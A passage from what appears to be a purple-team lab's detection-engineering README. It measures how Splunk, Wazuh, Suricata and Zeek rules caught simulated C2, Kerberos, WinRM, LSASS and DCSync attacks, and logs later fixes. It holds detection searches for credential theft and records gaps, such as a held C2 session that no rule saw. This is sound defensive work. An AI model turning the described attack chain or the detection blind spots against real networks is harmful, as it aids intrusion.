| eval t=strftime(_time,"%H:%M")
| eval phase=case(t>="12:03" AND t<="12:10","5 SPIDERMAN", t>="12:21" AND t<="12:22","6",
    t>="12:23" AND t<="12:25","7 pivot", t>="16:23" AND t<="16:26","7 second session",
    t>="16:39" AND t<="16:50","5 THEPUNISHER", t>="17:05" AND t<="17:08","8", t>="17:18" AND t<="17:21","10")
| where isnotnull(phase)
| eval text=coalesce('rule.description','alert.signature'), id=coalesce('rule.id','alert.signature_id'),
    level=coalesce('rule.level','alert.severity'), machine=coalesce('agent.name',src_ip." -> ".dest_ip)
| stats count by phase sourcetype machine id level text
```

| Phase | Wazuh | Suricata | Zeek |
| ----- | ----- | -------- | ---- |
| 5 C2 | ✗ silent on the sessions. The implant being written fires `92203` (level 6) once in each host's window | not measurable, see below | the JA4 in `ssl.log`, which `#14` already reads |
| 6 Pass-the-Ticket | ✗ silent | not measurable | the request is in `kerberos.log` and no rule reads it |
| 7 WinRM | **✓ `92110` (level 4)**, two at the pivot and three at 16:24 | not measurable; its `REQUEST_AUTH_UNRECOGNIZED` anomaly begins at 12:23:39, the second of the pivot | the Sigma logic matches 6 of 7 |
| 8 LSASS | **✓ `100200` (level 12)** | not measurable | n/a, no host visibility |
| 9 credential hives, DCSync | N/E | N/E | N/E |
| 10 persistence | **✓ `100210` (level 12)** | not measurable | n/a, no host visibility |

`61061` (level 10, application errors on THEPUNISHER) and `60104` (audit failures on HYDRA-DC) also appear
in most of these windows. They run all day and are not credited to a phase. (28 December 2026: the `61061` most likely comes from
[a corrupt Windows database on THEPUNISHER](#thepunishers-resource-database-was-corrupt-during-the-whole-project).)

### Suricata has never had a signature loaded

`suricata.yaml` on the sensor looks for rules in `/etc/suricata/rules`. The file with 52,794 `alert` rules
is in `/var/lib/suricata/rules`, written on 23 September. Every start-up line the log still holds, 21 of
them from 23 September to 26 December, reads `0 signatures processed`. The index agrees:

```
index=main sourcetype=suricata event_type IN (alert,anomaly) earliest=-60d latest=now
| stats count by event_type
```

502 `anomaly` events of seven kinds in 60 days, and not one `alert`.

> **Fixed 28 December 2026.** The path was corrected, 52,795 rules load, and the first alert came the same day. The noise is
> [measured](#suricata-has-signatures-now-and-what-they-cost). Everything below still holds for the runs, which were over.

So wherever this file says that Suricata was "silent", or that no signature fired, the sentence describes
the configuration and not the attack. Those cells read **not measurable**, and loading the rules now does
not change that for a run that is over. What stands is everything that does not come from a signature:
`flow`, `http`, `krb5`, `fileinfo` and the anomaly events, `weak_encryption` among them. v3 ran on the
same sensor, and [its README](../v3/README.md) already counts Suricata as evidence and not as rule coverage.

### WinRM was alerted on in both runs, at level 4

`92110` is a rule Wazuh ships, *Detected WinRM activity from ... to ...*, and nothing in this repository
mentioned it.

```
index=main sourcetype=wazuh rule.id=92110 earliest=-60d latest=now
| stats count min(_time) max(_time) by agent.name data.win.eventdata.destinationIp
```

| Run | Rows, SPIDERMAN to THEPUNISHER | When |
| --- | ------------------------------ | ---- |
| before, 6 Nov | 5 | two at 12:23:41, three at 16:24:40 |
| step 7, 4 Dec | 8 | 13:52:27 to 14:06:52; the pivot itself is at 13:52:26 |

This corrects every line here that says nothing on the estate alerts on phase 7. It does not make the
phase covered. Level 4 is below anything this lab treats as an alert, nobody was told, and no Splunk
search reads it.

It is a usable signal once the direction is added. In 60 days it wrote 69 rows on 5 of the 21 days the lab
was on: the 13 above, 47 from HYDRA-DC while the hosts were being administered, 7 from a workstation to
its own address, and 2 from THEPUNISHER to SPIDERMAN during the bundle 3 tests on 10 November. **One
workstation to the other is 15 rows, and 13 of them are the attack.**

### The 16:24 session delivered an implant, and nothing was collected

This file, CASE-08 and the incident report read the 6.59 MB that came back to SPIDERMAN at 16:24 as
collection, staged for the exfiltration an hour later. Three sources say otherwise:

| Time | Source | What it shows |
| ---- | ------ | ------------- |
| 16:24:38.964 | Zeek | SPIDERMAN to THEPUNISHER, 5985, 18.2 s, 6,594,812 bytes back |
| 16:24:40.066 | PowerShell `4104`, THEPUNISHER | the session's whole script: fetch `MicrosoftEdgeUpdate.exe` from the C2 host, then start it |
| 16:24:40.384 | Zeek | THEPUNISHER to the C2 host, port 80, 3.8 s, 34,391,761 bytes in |
| 16:24:41.465 | Wazuh `92207`, level 12 | that file written to `C:\Users\Public` by `wsmprovhost.exe` |
| 16:24:58.863 | Defender `1116`, then `1117` at 16:25:31 | the file detected and removed |

The script reads nothing on THEPUNISHER and sends nothing back. The 6.59 MB is most likely the download's
own progress output returned through the session; that part is an inference, and the absence of a
collection command is not. So **collection is withdrawn**, and so is "caught by nothing": Wazuh and
Defender both had this step within twenty seconds.

### `92213` at level 15 is PowerShell starting, not the implant

`92213`, *executable file dropped in folder commonly used by malware*, is credited in this file, in CASE-05
and in the incident report with catching the implant, and called the loudest event of the run. From 11:00
to 17:50 on 6 November it fired seven times, and all seven name a file called `__PSScriptPolicyTest_*.ps1`,
which PowerShell writes by itself when it starts.

```
index=main sourcetype=wazuh rule.id IN (92203,92207,92213) earliest="11/06/2026:11:00:00" latest="11/06/2026:17:50:00"
| table _time agent.name rule.id rule.level data.win.eventdata.targetFilename data.win.eventdata.image
```

Over 60 days it fired 1,638 times and on every one of the 21 days the lab was on. What did name the
implant is quieter: `92203` (level 6) at 12:02:44, 12:03:46 and 16:47:39, and `92207` (level 12) at
16:24:41. **The highest level on the implant itself is 12, not 15.** On 4 December 49 of the day's 142
`92213` rows are the same PowerShell file, so the 17 that step 7 credits to its escalation chain have not
been shown to belong to it.

### Both C2 rules fired on reconnects, and neither saw a session

```
index=main sourcetype=zeek source="*conn.log*" "192.168.182.133" NOT _raw="#*"
    earliest="11/06/2026:12:00:00" latest="11/06/2026:18:00:00"
| rex field=_raw "^(?P<ts>\S+)\t\S+\t(?P<orig_h>\S+)\t(?P<orig_p>\S+)\t(?P<resp_h>\S+)\t(?P<resp_p>\S+)\t(?P<proto>\S+)\t(?P<service>\S+)\t(?P<duration>\S+)\t(?P<orig_bytes>\S+)\t(?P<resp_bytes>\S+)"
| where resp_h="192.168.182.133" AND resp_p="443"
```

| Host | Connections | Length |
| ---- | ----------- | ------ |
| SPIDERMAN, first process | five from 12:04:15, a minute apart, then one at 12:09:15 | five of about zero seconds, then **13.8 hours** |
| SPIDERMAN, second process | four from 12:05:08, a minute apart, then one at 12:09:08 | four of about zero seconds, then **13.8 hours** |
| THEPUNISHER | one at 16:48:25 | **9.2 hours** |

`#2` needs more than five one-minute buckets and `#14` more than five handshakes. SPIDERMAN gave them
that because its implant failed to stay connected for five minutes. The alert at 12:10 was right and named
the right host, and it came from the failures. Once the sessions held, neither rule
had anything left to count, and THEPUNISHER's never gave them anything: one handshake, then nine hours,
with phase 8 run through it at 17:06. Step 7 reads the same way, since
[its firing came from the old implant's failed reconnects](#phase-5---sliver-c2-implant-2--fires--14-fingerprint-holds-threshold-slipped-by-the-session).

So the ticks for `#2` and `#14` mean *an implant that keeps reconnecting is caught*. **A C2 session that
connects once and stays is caught by neither rule, in either column.** Earlier on 26 December this file
called THEPUNISHER's silence correct. It is a gap.

**What closing it would cost was measured.** `#2` without its `| where beacons > 5`, over 60 days, with the
allowlist that is deployed today, returns 14 rows: the lab's implants on both hosts in all three runs, the
lab's own `nettest.exe`, and nine rows from two OneDrive programs in directories the allowlist does not
name, `OneDrive\<version>\OneDriveLauncher.exe` and `OneDrive\StandaloneUpdater\OneDriveSetup.exe`. With
those two added, the only row left that is not an implant is `nettest.exe`.

The "30.0 s with 23.9 s of jitter" quoted for SPIDERMAN is an artefact as well. It is two processes read as
one, each reconnecting every 60.0 s with less than 0.2 s of spread, and it overturns the main result of
[HUNT-02](hunts/HUNT-02-beacon-by-behaviour-not-path.md), where the re-measurement is.

### `60205`: silent in step 7, and its false positives counted

The step 7 plan predicted that Wazuh `60205` would fire on the spray. It did not. Between 00:41:00 and
00:52:26 on 4 December Wazuh recorded 25 audit failures (`60104`) from HYDRA-DC and one lockout (`60115`,
level 9), and no `60205`. The events arrived, so the silence is the rule's: the spray at 00:41 and the brute
force at 00:52 were eleven minutes apart, where on 6 November the two fell inside six seconds.

In 60 days it fired 19 times on 3 of the 21 days: twice on 30 October and twice on 6 November, both attack
runs, and 15 times on 6 December, the day SPIDERMAN's own machine account failed 15 logons against the
domain (`4776`, `0xC000006A`, 04:43 to 05:17). That the one caused the other fits and was not traced event
by event. On the other 18 days, none. The
[measurement owed below](#still-owed-to-this-matrix) asked for one clean day, and this is a better answer.

### `#8`, `#12` and `#13` over 60 days

```
index=* source="WinEventLog:Security" (EventCode=4740 OR EventCode=4662
    OR ((EventCode=4768 OR EventCode=4769) Ticket_Encryption_Type="0x17")) earliest=-60d latest=now
```

| Rule | What 60 days hold | Reading |
| ---- | ----------------- | ------- |
| `#12` Verify Account Lockout | three `4740`, on 6 November and 4 December | attack runs only, so it can be scheduled |
| `#13` RC4 Anomaly | 14 rows of `0x17`, on 30 October, 6 and 10 November, the last at 03:16:58 on 10 November | none since the DC refuses RC4, so it can be scheduled |
| `#8` DCSync from non-DC | 0 of 5,603 `4662` carry a replication GUID | **scheduled, and still without an input**: the audit subcategory it reads is [off again](infrastructure/hardening-baseline.md#why-the-three-did-not-hold-read-26-december-2026) |

`#13`'s positive test is done, in two halves. The rule returned nine rows on 10 November while RC4 was still
issued, and in step 7 a deliberate RC4 request was refused with `4771` `0xE`. Scheduling `#12` and `#13`
takes more than `enableSched = 1`: neither stanza has a `cron_schedule`, a trigger or a throttle yet.

> **Done 28 December 2026.** Both are scheduled, with a trigger and a throttle. `#8` has its input back and turned out to have
> [a second fault behind the first](#8-could-not-have-matched-even-with-its-input).

### The NTLM source is the DC's own screen being unlocked

All 27 `administrator` successes that held `NTLM Authentication Path` back are the same thing: a `4776` on
HYDRA-DC whose `Source_Workstation` is HYDRA-DC, beside a `4624` of Logon Type 7 from `127.0.0.1`. Over 60
days, 65 of 65 sit beside a Logon Type 7. The rule could not show this because it reads `Workstation_Name`, which is always
empty; the field is `Source_Workstation`.

With the unlocks set aside, 60 days leave four rows, all `fcastle` and all from a run or a test: successes
on 6 and 10 November, and policy denials on 10 November and 4 December. One detail matters for the fix.
Matching the two events inside a fixed five-second bucket missed one of the 65, where the `4776` at
20:48:34.974 and its logon at 20:48:35.059 fell on either side of the line.

> **Done 28 December 2026.** The rule reads `Source_Workstation`, sets the unlocks aside with two overlapping windows, and is
> scheduled. The four rows [come back](#the-other-rules-over-60-days) and no unlock does.

### Wazuh in step 9, two rules

`100210` fired on THEPUNISHER at 00:16:42 on 26 December, on the step 9 task: **✓ fires**, where in step 7 it
did not match. `100200` did not fire on phase 8 in step 7 or step 9. Its 13 rows since 10 November are all
Windows itself: eleven from `Sysmon64.exe`, one each from `csrss.exe` and `wininit.exe`. All three are on the
suppression list of the rule file loaded that evening. These reads come when a host boots or Sysmon
restarts, and neither had happened between the load and this reading, so the list is not yet shown to work.
(28 December 2026: after a restart of the DC it is [shown for `Sysmon64.exe` and `wazuh-agent.exe`](#the-wazuh-suppression-list-works-for-two-of-the-four-readers-it-names),
and not for the other two.)

### Owed to the next deployment

**All six were done on 28 December 2026**, in [the change window](#change-window-28-december-2026).

| Change | Why | Result, 28 December |
| ------ | --- | ------------------- |
| `#2`: drop `beacons > 5`, add the two OneDrive programs above | one held session is enough to matter, and the cost is measured | deployed. 5 rows in 60 days: four are implants, one is `nettest.exe` |
| `NTLM Authentication Path`: read `Source_Workstation`, group by host, set console unlocks aside, then schedule | four rows in 60 days, all real. The new search has to be run verbatim first | run verbatim, then deployed and scheduled. The same four events, in two rows |
| `#12` and `#13`: schedule, trigger and throttle | no benign row in the 21 lab days | scheduled every ten minutes |
| `5007` and `1116/1117`: descriptions still say the deployment is owed | it was done on 26 December | corrected |
| WinRM from one workstation to the other, as a rule that alerts | 13 of 15 rows in 60 days are the attack | deployed as a Splunk search on Zeek, 19 connections in 60 days: 17 the attack, 2 a test |
| Suricata: point `default-rule-path` at the rule file, test, restart, then measure the noise | nothing it says about signatures counts until then | 52,795 rules loaded, 46 alerts in 88 quiet minutes, none from a workstation or the DC |

## Change window, 28 December 2026

One day in the lab, with the three runs finished, to apply everything the comparison had kept on hold. Kali
stayed off, so nothing here is an attack: a rule is shown either by running it over the 60 days that contain the
attacks, or by a harmless test made on purpose. Times are CET. "60 days" means 29 October to 28 December, with
the lab on for 22 of them.

### What was deployed

Version 1.1.1 of the app went in through Splunk Web, with the previous one backed up outside `etc/apps/`, and
Splunk was restarted at 15:35:57.

```
| rest /servicesNS/-/-/saved/searches splunk_server=local count=0
| search eai:acl.app=purple_lab title="Purple*"
| eval scheduled=if(is_scheduled=1 AND disabled=0,"yes","NO")
| table title scheduled cron_schedule
```

At 15:36:41 it returned **24 searches, all 24 scheduled**. There were 21 and 17 before. What each row of the old
list came to is in [the table it was owed in](#owed-to-the-next-deployment), and three rules are new: WinRM
between the workstations, the honeypot, and Defender's upload of an unknown file.

### The 12.6 MB upload was Defender sending the lab's implants to Microsoft

`#15` was run over 60 days before it was scheduled, exactly as it ships now:

| Windows | What they are |
| ------- | ------------- |
| 44 | attack runs: 6 November 17:20 and 17:30, 41 on 4 December between 14:40 and 21:20, and 26 December 00:10 |
| 1 | a 100 MB test copy on 3 November |
| 4 | the upload this file has called benign since November |

Those four, beside the only four events of their kind that Defender wrote in the same 60 days:

```
source="WinEventLog:Microsoft-Windows-Windows Defender/Operational" EventCode=2050 earliest=-60d latest=now
| rex field=_raw "(?m)Filename:\s+(?<file>.+?)\s*$"
| rex field=_raw "(?i)Sha256:\s+(?<sha256>\w+)"
| table _time host file sha256
```

| `#15` window | Host, and where the bytes went | MB | Event 2050, same host | File Defender sent |
| ------------ | ------------------------------ | -- | --------------------- | ------------------ |
| 6 Nov 16:40 | THEPUNISHER, `20.209.97.107` | 12.8 (12.5 when first read) | 16:48:28 | `C:\Temp\GlobalProtect_Update.exe`, `1e677561...` |
| 4 Dec 16:00 | SPIDERMAN, `20.209.97.107` | 12.6 | 16:02:55 | `...\SplunkUniversalForwarder\bin\svc_update.exe`, `77f7668c...` |
| 26 Dec 00:00 | THEPUNISHER, `20.209.11.97` | 12.5 | 00:05:33 | `C:\Temp\GlobalProtect_Update.exe`, `041aa8bb...` |
| 28 Dec 14:50 | SPIDERMAN, `20.209.97.107` | 12.6 | 14:54:14 | `C:\Temp\GlobalProtect_Update2.exe`, `d8fd2cf7...` |

Four for four, and 97 to 100% of each window went to that one address. `ssl.log` names the other end as Azure
storage, `*.blob.core.windows.net`. When Defender has no verdict on a file it can [send a copy to
Microsoft](https://learn.microsoft.com/en-us/defender-endpoint/cloud-protection-microsoft-antivirus-sample-submission),
and each time the file it did not know was an implant of this lab. The last one came during the cleanup, which had
just opened that leftover file to check its hash before deleting it.

**So the "recurring benign source" was the attack all along, seen from the side.** This corrects the before-run
`#15` cell, the step 8 section and [CASE-06](investigations/CASE-06-exfil-uncalibrated-threshold.md). The bytes
were measured correctly every time. What was wrong was the word "benign", which came from the address belonging
to Microsoft. The step 8 section even says that the process could not be named from Sysmon. It could be named
from the Defender channel, which was in the same index and was not asked.

It also means that 6 November was not as quiet as this file says. The implant that [held a session for 9.2
hours](#both-c2-rules-fired-on-reconnects-and-neither-saw-a-session) with no rule seeing it had been uploaded by
Defender at 16:48:28, 49 seconds after it was written to disk. That event is now a rule of its own. Its limits:
it needs cloud protection, sample submission and a working internet path, a file Defender already knows is not
uploaded, and a place that builds its own software will see its own builds here.

`#15` is scheduled, still at 10 MB. Its output now names the destination that took most of the bytes and its
share, because that was the first question every time, and the throttle is per host and destination, so one row
cannot hide a different transfer from the same host for a day.

### `#8` could not have matched, even with its input

[Its input was missing](#8-12-and-13-over-60-days), and that was thought to be the whole fault. With the audit
subcategory back on, a harmless directory synchronisation query was run on the DC as `Administrator`, which asks
for the same replication right. It was run twice, and the DC wrote `4662` with the right's GUID both times, at
15:05:40 and 15:07:21. The shipped search, run about a minute after the first, returned **nothing**.

It compared the GUIDs with the `Properties` field, and Splunk puts only the first line there, `Control Access`.
The GUIDs are on the lines below it. The search now looks for them in the text of the event, and returns both.
So the rule had two faults, one behind the other, and repairing only the first would have left it as silent as
before, with the input present and nothing left to blame.

It raised its first alert on record at 15:40:03. The run's own DCSync phase stays `N/E`: this shows that the rule
works, not that it would catch a particular tool.

### The honeypot exists, and so does its rule

`svc_sqlreport` is an enabled account with an SPN and nothing else: no group but the default `Domain Users`, no
rights of its own, a random password that nobody kept, AES only. Nothing uses it, so a request for its ticket is
the alert. A ticket was requested from SPIDERMAN at 15:23:25 with `klist get`:

| Field | Value |
| ----- | ----- |
| Event | `4769` on HYDRA-DC |
| Requester | `Administrator@MARVEL.LOCAL` |
| Client | `::ffff:192.168.182.138` |
| Encryption | `0x12`, AES-256 |

The rule returned it. `Purple - Kerberoasting User-SPN Ticket` alerted on the same request at 15:30:01, before
the deployment, which is right as well: it is a user SPN that is not on its allowlist.

### The other rules, over 60 days

| Rule | Result | Reading |
| ---- | ------ | ------- |
| `#2`, without `beacons > 5` and with two more OneDrive entries | 5 rows | the implants and the lab's own `nettest.exe`. THEPUNISHER's single connect is among them now |
| `NTLM Authentication Path`, reading `Source_Workstation`, with console unlocks set aside | 2 rows, 4 events | all `fcastle`: denied on 10 November 03:50:27 and 4 December 02:13:03, succeeded on 6 November 11:48:12 and 10 November 03:48:51 |
| WinRM from one workstation to the other | 19 connections on 3 days | 7 on 6 November, 10 on 4 December, and 2 on 10 November from a firewall test |
| `#12` and `#13` | [read on 26 December](#8-12-and-13-over-60-days) | attack runs only, so both are scheduled every ten minutes |

The WinRM rule does not look at how a connection ended. The Sigma form does, and its list of `SF`, `S1` and `OTH`
leaves out every connection that was reset: `RSTO` occurs in both attack runs, one of the seven of 6 November among
them, and both connections of 10 November are `RSTR`.

### What alerted after the deployment

```
index=_audit action=alert_fired earliest="12/28/2026:15:36:00" latest=now
| stats count min(_time) as first max(_time) as last by ss_name
```

| Rule | Alerted | Why |
| ---- | ------- | --- |
| `Defender Uploaded an Unknown File (2050)` | 15:40:02 | the file touched during the cleanup |
| `Honeypot SPN Ticket Request` | 15:40:02 | the test |
| `DCSync from non-DC` | 15:40:03 | the test |
| `Large Outbound Transfer` | 15:45:01 | the same upload, by volume |

Read last at 16:15:38, with all three Windows hosts restarted in between: these four and nothing else. All four
were expected. The throttle survived the upgrade too: at 15:40:04 the Kerberoasting rule matched its row again
and suppressed it.

Between the deployment of 26 December and this one, four alerts were seen. `1116/1117` raised its first that
evening at 21:30:03: Defender had found `C:\Windows\Temp\svc.exe` on SPIDERMAN, a file left from step 7, at
21:29:39, as `Trojan:Win32/Gracing.I`, and logged that it had acted on it at 21:30:12. `Wazuh Sensor Health`
followed on 28 December at 14:15:06, while the lab was being started, `1116/1117` again at 15:00:03, during the
cleanup, and `Kerberoasting User-SPN` at 15:30:01, on the test above.

**`Kerberoasting Detection - TGS Source Anomaly` is disabled.** That is the rule outside the app which
[CASE-07](investigations/CASE-07-the-loudest-rule-is-not-in-the-repo.md) found firing 28 times in a week to
nobody. It read `disabled=1` at 15:47:58.

### Suricata has signatures now, and what they cost

`default-rule-path` points at `/var/lib/suricata/rules`. The start-up log reads 52,795 rules loaded and none
failed. The first alert on record from this sensor came at 13:40:50 UTC, `GPL ATTACK_RESPONSE id check returned
root`, from a test packet sent for that purpose. `HOME_NET` had been the whole `/24`, Kali included, so a signature
written for traffic from outside could not match the attacker. It now ends at `.159` and leaves out `.132` and
`.133`: Kali counts as external, and every other machine of the lab as internal.

```
index=main sourcetype=suricata event_type=alert earliest="12/28/2026:14:47:47" latest=now
| stats count min(_time) as first max(_time) as last values(src_ip) values(dest_ip) by alert.signature alert.severity
```

| Signature | Count in 88 minutes | What it is |
| --------- | ------------------- | ---------- |
| `ET WEB_SPECIFIC_APPS Splunk ... CVE-2018-11409` | 23 | the analyst's own browser, using Splunk Web from `.1` |
| `STREAM CLOSEWAIT FIN out of window` | 19 | between the same two machines |
| `STREAM ... suspected RST injection` | 3 | all at 15:35:57, when Splunk was restarted |
| `STREAM reassembly overlap` | 1 | the same browser |

No packet behind these 46 came from a workstation or from the DC. **No saved search reads these alerts**, so they
are evidence and not yet an alarm. No attack has been run against the signatures either: every Suricata cell of the
three runs stays *not measurable*.

### The Wazuh suppression list works for two of the four readers it names

`100200` should fire on a program that reads LSASS and stay quiet for the Windows and monitoring processes on
[its list](#wazuh-in-step-9-two-rules). The DC was restarted to make them read it:

| Reader | Read LSASS, `0x1fffff` | Shown to be suppressed |
| ------ | ---------------------- | ---------------------- |
| `Sysmon64.exe` | 15:54:34 | **yes** |
| `wazuh-agent.exe` | 15:53:51 | **yes** |
| `csrss.exe`, `wininit.exe` | 15:53:27 | not shown: 22 seconds before the first Wazuh alert of that boot |

Between 15:53:49 and 15:57:17 the index took in 890 Wazuh alerts from the DC, and none of them is `100200`. The
first two readings are inside that window and the third is not, so its silence says nothing. For `Sysmon64.exe` the
silence means something, because the same reading used to alert: it is [11 of the 13 `100200`
rows](#wazuh-in-step-9-two-rules) from before it was put on the list.

**In Splunk the same four readers are shown to be quiet, all of them.** `#10` leaves them out by full path, and
`0x1fffff` is on its list of masks. The four readings above were in the index, returned by the same mask list with
nothing left out:

```
index=main host=HYDRA-DC EventCode=10 TargetImage="*lsass.exe"
    GrantedAccess IN ("0x1438","0x143a","0x1f0fff","0x1f1fff","0x1f2fff","0x1f3fff","0x1fffff")
    earliest="12/28/2026:15:48:00" latest=now
| table _time host SourceImage GrantedAccess
```

The rule itself runs every ten minutes over the last 24 hours and raised nothing up to 16:15:38. The [false positive
that 6 November found](README.md#before-run-detection-measurement-6-nov-2026---two-cells-closed-and-a-false-positive-source-the-benign-window-could-not-see)
had come back on 25 December. After this restart it did not.

### THEPUNISHER's resource database was corrupt during the whole project

`C:\Windows\System32\SRU\SRUDB.dat` is where Windows records network and energy use per program. On THEPUNISHER
its content was damaged: the two errors that were read in full both name page 1135. Windows logged the failure
9,494 times between 15:08:02 and 16:06:13 on 28 December, and **497,500 times in 60 days, on every one of the 22
lab days**. It was already so on the first of them, 29 October, and when it began is not known. These errors are
also the likely source of the `61061` that runs through [the before
column](#the-before-columns-other-three-layers-phases-5-to-10).

Nothing in this repository was concluded from that database, so no cell changes. What follows from it is that it
could not have been used as evidence on that host. The damaged files were moved to `C:\sru-backup-28dec` and
Windows made new ones at 16:11:52. No error came after 16:09:23, and the reading stopped at 16:15:19, so that is
six minutes and not a proof.

### The state the estate was left in

- **What the runs had left behind is gone** from both workstations: the implants, the saved registry hives, the
  scheduled task, the script the forwarder was made to run, and the shadow copy of 4 December.
- **The way to SYSTEM that [step 7 found on
  SPIDERMAN](#after-run-step-7-measured-4-dec-2026---the-fresh-full-re-run) is closed** on both workstations.
  The everyday user of each host had full control of the Splunk forwarder's folder, and that permission was
  removed.
- **The three settings that had not held are set in group policy**, and [they held through a
  restart](infrastructure/hardening-baseline.md#change-window-28-december-2026).
- After the restarts every machine was sending, 19 seconds behind at most, and all eight Windows channels
  arrived from all three hosts. The fault of [22
  December](#thepunisher-sent-no-windows-logs-for-eight-hours-and-seven-alerts-went-unanswered---22-dec-2026)
  did not come back.

### The end state of every search

The plan [asks for one of three](README.md#benign-baseline---the-measurement-that-comes-first): scheduled with a
measured threshold, scheduled with values that belong to this lab, or deleted. A rule whose benign source was never
exercised [may not call itself measured](benign-baseline.md#conventions-this-measurement-reports-under) on the strength of a zero. No search was deleted, and none is in
the fourth state which that page adds, for a rule left unscheduled.

| End state | Searches |
| --------- | -------- |
| Scheduled, threshold measured (9) | `#1` LOLBin, `#3` Kerberoasting RC4, `#5` Password Spray, `#6` Spray Success, `#7` SAM Hive Dump, `#9` Scheduled Task, `#10` LSASS and `#14` JA4 [in the benign window](benign-baseline.md#results); `#13` RC4 Anomaly [over 60 days](#8-12-and-13-over-60-days) |
| Scheduled, values belong to this lab (14) | the fourteen in the table below, each with what has to be measured again somewhere else |
| Scheduled, and silence is the expected result (1) | the honeypot, [the exception the plan names](README.md#the-honeypot-needs-a-rule-or-it-is-just-an-account) |

"Measured" is a statement about false positives and not about coverage: `#1` was never given an attack in v4. And
two of the nine have fired on something harmless outside that window. `#10` did when Sysmon on the DC started, and
[is quiet there now](#the-wazuh-suppression-list-works-for-two-of-the-four-readers-it-names). It did on
[an installer](#the-alert-history-of-4-to-6-december-read-28-december-2026) too, on 6 December, and that one is still in. `#6` did on
the clock error that this lab makes when it goes back to a snapshot, and [stays as it is on
purpose](#still-owed-to-this-matrix).

| Search | What belongs to this lab | Measure again elsewhere |
| ------ | ------------------------ | ----------------------- |
| `#2` C2 Beacon | six OneDrive paths allowed, from two users | every program that calls out from `AppData`, `ProgramData`, `Temp` or `Users\Public`: browser updaters, Teams, installers |
| `#4` Kerberoasting User-SPN | one account allowed, for one service, from two addresses | which accounts ask for which service as a matter of routine, and from where |
| `#8` DCSync | no benign rate at all: its input exists [since 28 December](#8-could-not-have-matched-even-with-its-input) | who replicates by right: read-only domain controllers, directory synchronisation, backup |
| `#11` Kerbrute | 50 requests and 20 names in a minute, never tested by anything harmless, because [this DC writes no `0x6`](#11---kerbrute-user-enumeration-phase-1--silent-structural) | whether the DC writes `0x6` at all, and then how many unknown names a broken client asks for |
| `#12` Account Lockout | no user ever locked themselves out: [three `4740` in 60 days](#8-12-and-13-over-60-days), all from attack runs | how many lockouts an ordinary week has |
| `#15` Large Outbound | 10 MB in ten minutes, above [the floor that two users make](#what-this-measures) | the volume per host, and the destinations that take most of it: backup, cloud storage, Defender |
| `NTLM Authentication Path` | a list of four accounts, and one DC that is unlocked at its own screen | which accounts still use NTLM, and from which machine |
| WinRM between workstations | the addresses of two workstations | the range of the workstations, and who administers from one |
| `2050` Defender upload | four files in 60 days, [all of them implants](#the-126-mb-upload-was-defender-sending-the-labs-implants-to-microsoft) | how often the estate's own or rare software is sent, and from which path |
| `5007` Defender setting weakened | three rows, all from this lab's own change of 10 November | which tool or policy changes these settings as a matter of routine |
| `1116/1117` Defender detection | 27 rows to 26 December, all from attacks and tests | how many detections an ordinary week has, and how many are only unwanted software |
| Telemetry Gap, Sensor Feed Stale, Wazuh Sensor Health | 20 minutes without a feed, 5 without a heartbeat, and a list of three Windows hosts. They watch the collection and not an attacker, so [the benign window left them out](benign-baseline-queries.md); each was tested by stopping what it watches or on a real outage | how long each feed is quiet when nothing is wrong, and one's own list of hosts |

### What this day does not show

- **No attack ran after the deployment.** Four rules have alerted on the instance since then. The changed `#2`,
  `#12`, `#13`, NTLM and WinRM searches returned the right rows when run by hand, and have not yet alerted by
  themselves.
- **Two phases still have no rule that alerts on them**: Pass-the-Ticket, and the account enumeration that only
  Zeek sees.
- **Alerts still go to nobody.** They are recorded in Splunk, and no notification action is set.
- **The repaired resource database** has to be read again after the next start.
- **The DC's firewall log was not seen arriving** in the one quarter of an hour that was read by source type, 14:13
  to 14:28, when both workstations sent theirs. Its lines used to be late DNS replies being dropped, and [their
  cause was repaired on 22 December](#the-repair-and-what-it-changes), so silence is what the repair predicts. That
  the input still works was not tested.
- **The Splunk licence ends on 29 March 2027.** Without a new one the instance can only go on as [Splunk
  Free](https://help.splunk.com/en/splunk-enterprise/administer/admin-manual/10.2/configure-splunk-licenses/about-splunk-free), which has no alerting, so none of the 24 rules would raise an alert.

## HYDRA-DC on 6 November, searched on 29 December 2026

[The incident report](incident-report.md) rests on two statements that v4 had never measured: that both stolen accounts are
Domain Admins, and that nothing was seen on the domain controller. Both were checked with the lab running.

### Both stolen accounts are Domain Admins

`net user <account> /domain` on HYDRA-DC, 29 December:

| Account | Groups |
| ------- | ------ |
| `fcastle` | **Domain Admins**, Domain Users, Protected Users |
| `SQLService` | **Domain Admins**, **Enterprise Admins**, **Schema Admins**, Administrators, Group Policy Creator Owners, Domain Users, Protected Users |

They were Domain Admins on 6 November too. From 31 October on, the DC recorded two additions to a group (`4728`), and both are
the additions to Protected Users of 10 November. For `fcastle` no earlier reading was found: [the table in
v2](../v2/01_lab_setup.md#active-directory-users) had the group and no proof of it.

### What the DC recorded that day

```
index=main host=HYDRA-DC earliest="11/06/2026:11:00:00" latest="11/07/2026:03:00:00"
    EventCode IN (4624,4769,4720,4722,4724,4728,4732,4738,4756,4697,4698,7045)
| eval who=coalesce(mvindex(Account_Name,-1),"-"), src=coalesce(Source_Network_Address,Client_Address,"-"),
    what=coalesce(Group_Name,Service_Name,Task_Name,"-"), logon=coalesce(Logon_Type,"-")
| search NOT who IN ("*$","*$@*","SYSTEM","ANONYMOUS LOGON","DWM-*","UMFD-*","LOCAL SERVICE","NETWORK SERVICE")
| stats count min(_time) as first max(_time) as last by EventCode who logon src what
```

17 events. Seven are the DC being unlocked at its own screen. The other ten:

| Time | Event | Account | From | For |
| ---- | ----- | ------- | ---- | --- |
| 11:48:12 | `4624`, type 3 | `fcastle` | `.133` | |
| 11:48:12 | `4769` | `fcastle` | `.133` | `SQLService` |
| 12:05:26 | `4624`, type 3, and two `4769` | `Administrator` | `.138` | `HYDRA-DC$`, `krbtgt` |
| 12:23:39 | `4769` | `SQLService` | `.138` | `THEPUNISHER$` |
| 15:23:49 | `4624`, type 3 | `Administrator` | `.137` | |
| 19:40:06 | `4624`, type 3, and two `4769` | `Administrator` | `.137` | `HYDRA-DC$`, `krbtgt` |

- **One logon by a stolen account**: `fcastle` from Kali, in the second in which it asked for the ticket. `SQLService` did
  not log on to the DC. Its ticket was used for THEPUNISHER.
- **No account was created, no password was reset, and nobody was added to a group.** That silence can be trusted, because the same
  index holds a password reset of 2 November (`4724`), and the additions of 10 November. Removals and deletions were not searched for.
- **No new service and no new task.** For a service no such check of the log was made.
- It does not show whether passwords were copied from the DC. [The record of that was off](#8-could-not-have-matched-even-with-its-input).

### The password of the domain Administrator was saved on both workstations

